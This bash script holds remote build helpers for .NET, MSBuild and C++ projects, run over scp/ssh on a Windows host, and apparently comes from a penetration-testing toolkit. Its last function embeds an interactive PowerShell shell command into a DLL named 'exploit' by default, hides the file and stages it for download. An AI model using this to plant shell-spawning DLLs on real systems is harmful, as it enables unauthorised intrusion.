#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

build_dotnet() {
    echo "Building dotnet project"   
    dotnet_project_name="$1"
    if [[ -z "$dotnet_project_name" ]]; then
        echo "Project name is required"
        return 1
    fi  
    local dotnet_project_dir="$dotnet_project_name"
    #force all compilations to minimally have a project dir
    if [[ ! -d "$dotnet_project_dir" ]]; then
        echo "Project directory $dotnet_project_dir does not exist"
        return 1
    fi
    if [[ -z $target_build_dir ]]; then
        target_build_dir="build"
    fi
    if [[ ! -d $dotnet_project_dir/$target_build_dir ]]; then
        mkdir -p $dotnet_project_dir/$target_build_dir
    fi
    if [[ ! -z $target_architecture ]]; then
        dotnet_target_platform="$target_architecture"
    fi
    if [[ -z  $dotnet_target_platform ]]; then
        dotnet_target_platform="x64"
    fi
    local dotnet_additional_options_local=$dotnet_additional_options
    if [[ ! -z $dotnet_target_framework ]]; then
        dotnet_additional_options_local+=" /p:TargetFramework=$dotnet_target_framework"
    fi
    local dotnet_prebuild_command_local=""
    if [[ ! -z $dotnet_prebuild_command ]]; then
        dotnet_prebuild_command_local="$dotnet_prebuild_command && "
    fi
    #for legacy dotnet
    local dotnet_target_framework_version_local=""
    if [[ ! -z $dotnet_target_framework_version ]]; then
        dotnet_additional_options_local+="/p:TargetFrameworkVersion=$dotnet_target_framework_version"
    fi
    target_zip_file=$target_build_dir.zip    
    local build_command=""
    local zip_command="tar -a -c -f $target_zip_file $target_build_dir"
    local project_zip_file="$dotnet_project_name.zip"
    build_command+="tar -xf $project_zip_file && cd $dotnet_project_name && "
    zip_command="cd $dotnet_project_name && $zip_command"
    local build_zip_file="$dotnet_project_name/$target_zip_file"
    
    local publish_option=""
    if [[ ! -z "$single_executable" ]] && [[ "$single_executable" == "true" ]]; then
        echo "Building single executable"
        publish_option="-p:PublishSingleFile=true"
    fi
    local dotnet_project_file=""    
    if [[ ! -z $dotnet_command ]] && [[ $dotnet_command == "publish" ]] ; then
        dotnet_project_file=$dotnet_project_name.csproj
        if [[ ! -f "$dotnet_project_dir/$dotnet_project_file" ]]; then
            echo "Project file $dotnet_project_file does not exist in the project directory"
            return 1
        fi
        build_command+="dotnet publish $dotnet_project_file -c Release -r win-x64 --self-contained false $publish_option -o build $dotnet_additional_options_local"
        output_file="$dotnet_project_name.exe"
    elif [[ ! -z $dotnet_command ]] && [[ $dotnet_command == "csc" ]] ; then
        dotnet_project_file=$dotnet_project_name.cs
        if [[ ! -f "$dotnet_project_dir/$dotnet_project_file" ]]; then
            echo "Project file $dotnet_project_file does not exist in the project directory"
            return 1
        fi
        build_command+="C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe $dotnet_project_file $dotnet_additional_options_local"
        build_command+=" && move $dotnet_project_name.exe build\\$dotnet_project_name.exe"
        output_file="$dotnet_project_name.exe"
    elif [[ ! -z $dotnet_command ]] && [[ $dotnet_command == "msbuild" ]] ; then
        dotnet_project_file=$dotnet_project_name.csproj
        if [[ -f "$dotnet_project_dir/$dotnet_project_file" ]]; then
            build_command+="nuget.exe restore && msbuild $dotnet_project_file /p:Configuration=Release /p:Platform=\"$dotnet_target_platform\" /p:OutputPath=..\\$target_build_dir $dotnet_additional_options_local"
            output_file="$dotnet_project_name.exe"
        else
            dotnet_project_file=$dotnet_project_name.sln
            if [[ -f "$dotnet_project_dir/$dotnet_project_file" ]]; then
                build_command+="nuget.exe restore && \"C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\MSBuild\\Current\\Bin\\MSBuild.exe\" $dotnet_project_file /p:Configuration=Release /p:Platform=\"$dotnet_target_platform\" /p:OutputPath=..\\$target_build_dir $dotnet_additional_options_local"
                output_file="$dotnet_project_name.exe"
            else
                echo "Project file $dotnet_project_file does not exist in the project directory"
                return 1
            fi
        fi
    
    else
        echo "Defaulting to dotnet build for $dotnet_project_dir"
        dotnet_project_file=$dotnet_project_name.csproj
        if [[ -f "$dotnet_project_dir/$dotnet_project_file" ]]; then            
            echo "Found project file $dotnet_project_file in the project directory"
            build_command+="$dotnet_prebuild_command_local dotnet build $dotnet_project_file -c Release -o $target_build_dir /p:Platform=\"$dotnet_target_platform\" /p:OutputPath=..\\$target_build_dir $dotnet_additional_options_local"
            csproj=$(cat $dotnet_project_dir/$dotnet_project_file)
            if [[ $csproj == *"<OutputType>Exe"* ]]; then
                output_file="$dotnet_project_name.exe"
            else
                output_file="$dotnet_project_name.dll"
            fi
        else
            dotnet_project_file=$dotnet_project_name.sln
            if [[ -f "$dotnet_project_dir/$dotnet_project_file" ]]; then
                echo "Found solution file $dotnet_project_file in the project directory"
                build_command+="$dotnet_prebuild_command_local dotnet build $dotnet_project_file -c Release /p:Platform=\"$dotnet_target_platform\" /p:OutputPath=..\\$target_build_dir $dotnet_additional_options_local"
                csproj_file="$dotnet_project_dir/$(cat $dotnet_project_dir/$dotnet_project_file | grep -oP "\"\K[^\"]+\.csproj" | sed 's/\\/\//g')"
                echo "Found csproj file: $csproj_file"
                if [[ -f $csproj_file ]]; then
                    csproj=$(cat $csproj_file)
                    if [[ $csproj == *"<OutputType>Exe"* ]]; then
                        output_file="$dotnet_project_name.exe"
                    else
                        output_file="$dotnet_project_name.dll"
                    fi                        
                fi            
            else
                echo "Project file $dotnet_project_file does not exist in the project directory"
                return 1
            fi
        fi

    fi   
    echo "Output file: $output_file"
    echo "Build command: $build_command"
    echo "Zip command: $zip_command"
    if [[ -f "$dotnet_project_name.done" ]]; then
        echo "Dotnet project already built, skipping build"
        return 0
    fi
    if [[ -f "$target_zip_file" ]]; then
        rm "$target_zip_file"
    fi    
    if [[ -f "$project_zip_file" ]]; then
        rm "$project_zip_file"
    fi
    zip -r "$project_zip_file" "$dotnet_project_dir"
    scp "$project_zip_file" "$windows_username@$windows_computername:~/$project_zip_file"
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy project zip file to remote"
        return 1
    fi
    ssh $windows_username@$windows_computername "$build_command"
    if [[ $? -ne 0 ]]; then
        echo "Build command failed on remote"
        return 1
    fi
    ssh $windows_username@$windows_computername "$zip_command"
    if [[ $? -ne 0 ]]; then
        echo "Zip command failed on remote"
        return 1
    fi
    scp "$windows_username@$windows_computername:~/$build_zip_file" .
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy build zip file from remote"
        return 1
    fi
    touch "$dotnet_project_name.done"
}

run_dotnet() {
    local dotnet_project_name="$1"
    if [[ -z "$dotnet_project_name" ]]; then
        echo "Project name is required"
        return 1
    fi
    if [[ -z $target_command ]]; then
        echo "Target command is required"
        return 1
    fi
    local command="tar -xf $target_zip_file"
    command+=" && cd $target_build_dir && $target_command"
    local zip_command="tar -a -c -f $target_zip_file $target_build_dir"
    echo "Command to run on target: $command"
    echo "Zip command to run on target: $zip_command"

    scp "$target_zip_file" "$windows_username@$windows_computername:~/$target_zip_file"
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy target zip file to remote"
        return 1
    fi
    ssh $windows_username@$windows_computername "$command"
    if [[ $? -ne 0 ]]; then
        echo "Command failed on remote"
        return 1
    fi
    ssh $windows_username@$windows_computername "$zip_command"
    if [[ $? -ne 0 ]]; then
        echo "Zip command failed on remote"
        return 1
    fi
    scp "$windows_username@$windows_computername:~/$target_zip_file" .
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy target zip file from remote"
        return 1
    fi
}

build_windows_msbuild() {
    msbuild_project_name=$1
     if [[ ! -d "$msbuild_project_name" ]]; then
        echo "Project directory $msbuild_project_name does not exist"
        return 1
    fi   
    local msbuild_project_dir="$msbuild_project_name"
    if [[ ! -d "$msbuild_project_dir" ]]; then
        echo "Project directory $msbuild_project_dir does not exist"
        return 1
    fi  
    if [[ -z $msbuild_configuration ]]; then
        msbuild_configuration="Release"
    fi
    if [[ ! -z $target_architecture ]]; then
        msbuild_platform="$target_architecture"
    fi
    if [[ -z $msbuild_platform ]]; then
        msbuild_platform="Any CPU"
    fi
    if [[ -z $msbuild_target_platform_version ]]; then
        msbuild_target_platform_version="10.0"
    fi
    if [[ -z $msbuild_runtime_library ]]; then
        msbuild_runtime_library="MultiThreadedDll"
    fi
    if [[ -z $msbuild_platform_toolset ]]; then
        msbuild_platform_toolset="v143"
    fi
    if [[ -z $target_build_dir ]]; then
        target_build_dir="build"
    fi
    if [[ -z $msbuild_project_filetype ]]; then
        msbuild_project_filetype="sln"
    fi
    if [[ ! -d $msbuild_project_dir/$target_build_dir ]]; then
        mkdir -p $msbuild_project_dir/$target_build_dir
    fi
    local msbuild_output_dir_path_local=""
    if [[ ! -z $msbuild_output_dir_path ]]; then
        msbuild_output_dir_path_local="$msbuild_output_dir_path"
    else
        echo "msbuild_output_dir_path is not set, using default: ..\\"
        msbuild_output_dir_path_local="..\\"
    fi
    local cl_option=""
    if [[ $msbuild_use_cl == "true" ]]; then
        if [[ $msbuild_runtime_library  == "MultiThreaded" ]]; then
            cl_option="/MT"
        else
            cl_option="/MD"
        fi
        cl_option="set _CL_=$cl_option && set CL= && "
    fi
    local call_vcvars=""
    if [[ $msbuild_call_vcvars == "true" ]]; then
        call_vcvars="call \"C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\VC\\Auxiliary\\Build\\vcvarsall.bat\" x64 && set && "
    fi
    local msbuild_additional_prebuild_commands_local=""
    if [[ ! -z $msbuild_use_nuget_restore ]] && [[ $msbuild_use_nuget_restore == "true" ]]; then
        msbuild_additional_prebuild_commands_local="nuget.exe restore && $msbuild_additional_prebuild_commands_local"
    fi    
    if [[ ! -z $msbuild_additional_prebuild_commands ]]; then
        msbuild_additional_prebuild_commands_local="$msbuild_additional_prebuild_commands && "
    fi
    local msbuild_additional_options_local=""
    if [[ ! -z $msbuild_additional_options ]]; then
        msbuild_additional_options_local="$msbuild_additional_options"
    fi
    target_zip_file=$target_build_dir.zip    
    local build_command=""
    local zip_command="tar -a -c -f $target_zip_file $target_build_dir"
    local project_zip_file="$msbuild_project_name.zip"
    build_command+="tar -xf $project_zip_file && cd $msbuild_project_name && "
    zip_command="cd $msbuild_project_name && $zip_command"
    local build_zip_file="$msbuild_project_name/$target_zip_file"    
    build_command+="$cl_option $msbuild_additional_prebuild_commands_local msbuild $msbuild_project_name.$msbuild_project_filetype /t:Rebuild /p:Configuration=$msbuild_configuration /p:Platform=\"$msbuild_platform\" /p:WindowsTargetPlatformVersion=$msbuild_target_platform_version /p:OutDir=$msbuild_output_dir_path_local$target_build_dir\\ /p:PlatformToolset=$msbuild_platform_toolset /p:Optimization=Disabled $msbuild_additional_options_local"
    echo "Build command: $build_command"
    echo "Zip command: $zip_command"
    if [[ -f "$msbuild_project_name.done" ]]; then
        echo "MSBuild project already built, skipping build"
        return 0
    fi
    if [[ -f "$target_zip_file" ]]; then
        rm "$target_zip_file"
    fi    
    if [[ -f "$project_zip_file" ]]; then
        rm "$project_zip_file"
    fi
    zip -r "$project_zip_file" "$msbuild_project_dir"
    scp "$project_zip_file" "$windows_username@$windows_computername:~/$project_zip_file"
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy project zip file to remote"
        return 1
    fi
    ssh $windows_username@$windows_computername "$build_command"
    if [[ $? -ne 0 ]]; then
        echo "Build command failed"
        return 1
    fi
    ssh $windows_username@$windows_computername "$zip_command"
    if [[ $? -ne 0 ]]; then
        echo "Zip command failed"
        return 1
    fi
    scp "$windows_username@$windows_computername:~/$build_zip_file" .
    if [[ $? -ne 0 ]]; then
        echo "Failed to copy target zip file from remote"
        return 1
    fi
    touch "$msbuild_project_name.done"
}

create_windows_dll_in_windows() {
    local command=""
    if [[ -z $zip_program_path ]]; then
        zip_program_path="C:\\Program Files\\7-Zip\\7z.exe"
    fi
    if [[ -z "$cpp_project_dir" ]]; then
        cpp_project_dir="cpp_project"
    fi
    if [[ ! -d "$cpp_project_dir" ]]; then
        mkdir "$cpp_project_dir"
    fi
    if [[ ! -z "$cmd" ]] && [[ -z "$command" ]]; then
        command="$cmd"
    fi
    if [[ -z "$command" ]]; then
        command=$(get_powershell_interactive_shell)
    fi
    if [ -z "$windows_target_filename" ]; then
        windows_target_filename="exploit"
    fi
    if [[ -z "$project_zip_file" ]]; then
        project_zip_file="$cpp_project_dir.zip"
    fi
    if [[ -z "$cpp_file_location" ]]; then
        cpp_file_location="$SCRIPTDIR/../c/run_windows_dll.cpp"
    fi
    local cpp_project_file_location="$cpp_project_dir/$windows_target_filename.cpp"
    cp "$cpp_file_location" "$cpp_project_file_location"
    if [[ -z $cpp_project_output_dir ]]; then
        cpp_project_output_dir="$cpp_project_dir/output"
    fi
    if [[ -d "$cpp_project_output_dir" ]]; then
        rm -rf "$cpp_project_output_dir"
    fi
    if [[ ! -d "$cpp_project_output_dir" ]]; then
        mkdir -p "$cpp_project_output_dir"
    fi
    string_length=${#command}
    echo "The length of the cmd string is: $string_length" >> $trail_log
    command=$(echo $command | sed -E 's/"/\\"/g')
    command=$(escape_sed "$command")
    sed -E -i "s/\{command\}/$command/g" "$cpp_project_file_location"
    cp "$SCRIPTDIR/../ps1/compile_visualstudio_cpp.ps1" .
    sed -E -i "s/\{cpp_source\}/$windows_target_filename.cpp/g" compile_visualstudio_cpp.ps1
    if [[ ! -z "$cpp_args" ]]; then
        sed -E -i "s/\{cpp_args\}/$cpp_args/g" compile_visualstudio_cpp.ps1
    else
        sed -E -i "s/\{cpp_args\}/\/LD/g" compile_visualstudio_cpp.ps1
    fi
    cp compile_visualstudio_cpp.ps1 "$cpp_project_dir/"
    if [[ -f "$project_zip_file" ]]; then
        rm "$project_zip_file"
    fi
    zip -r "$project_zip_file" "$cpp_project_dir"
    scp "$project_zip_file" "$windows_username@$windows_computername:~/$project_zip_file" 
    local clean_command="del /S /Q /F $cpp_project_dir && rmdir /S /Q $cpp_project_dir"
    local build_command="tar -xf $project_zip_file && cd $cpp_project_dir && powershell -ExecutionPolicy Bypass -File compile_visualstudio_cpp.ps1"
    local hide_command="attrib +h $cpp_project_dir/$windows_target_filename.dll"
    local zip_command="del $project_zip_file && cd /D $cpp_project_dir && \"$zip_program_path\" a -tzip ..\\$project_zip_file $windows_target_filename.dll"
    ssh $windows_username@$windows_computername "$clean_command"
    ssh $windows_username@$windows_computername "$build_command"
    ssh $windows_username@$windows_computername "$hide_command"
    ssh $windows_username@$windows_computername "$zip_command"
    scp "$windows_username@$windows_computername:~/$project_zip_file" $cpp_project_output_dir
    generate_windows_download "$cpp_project_output_dir/$project_zip_file" "$project_zip_file"
    echo "tar -xf $project_zip_file"
}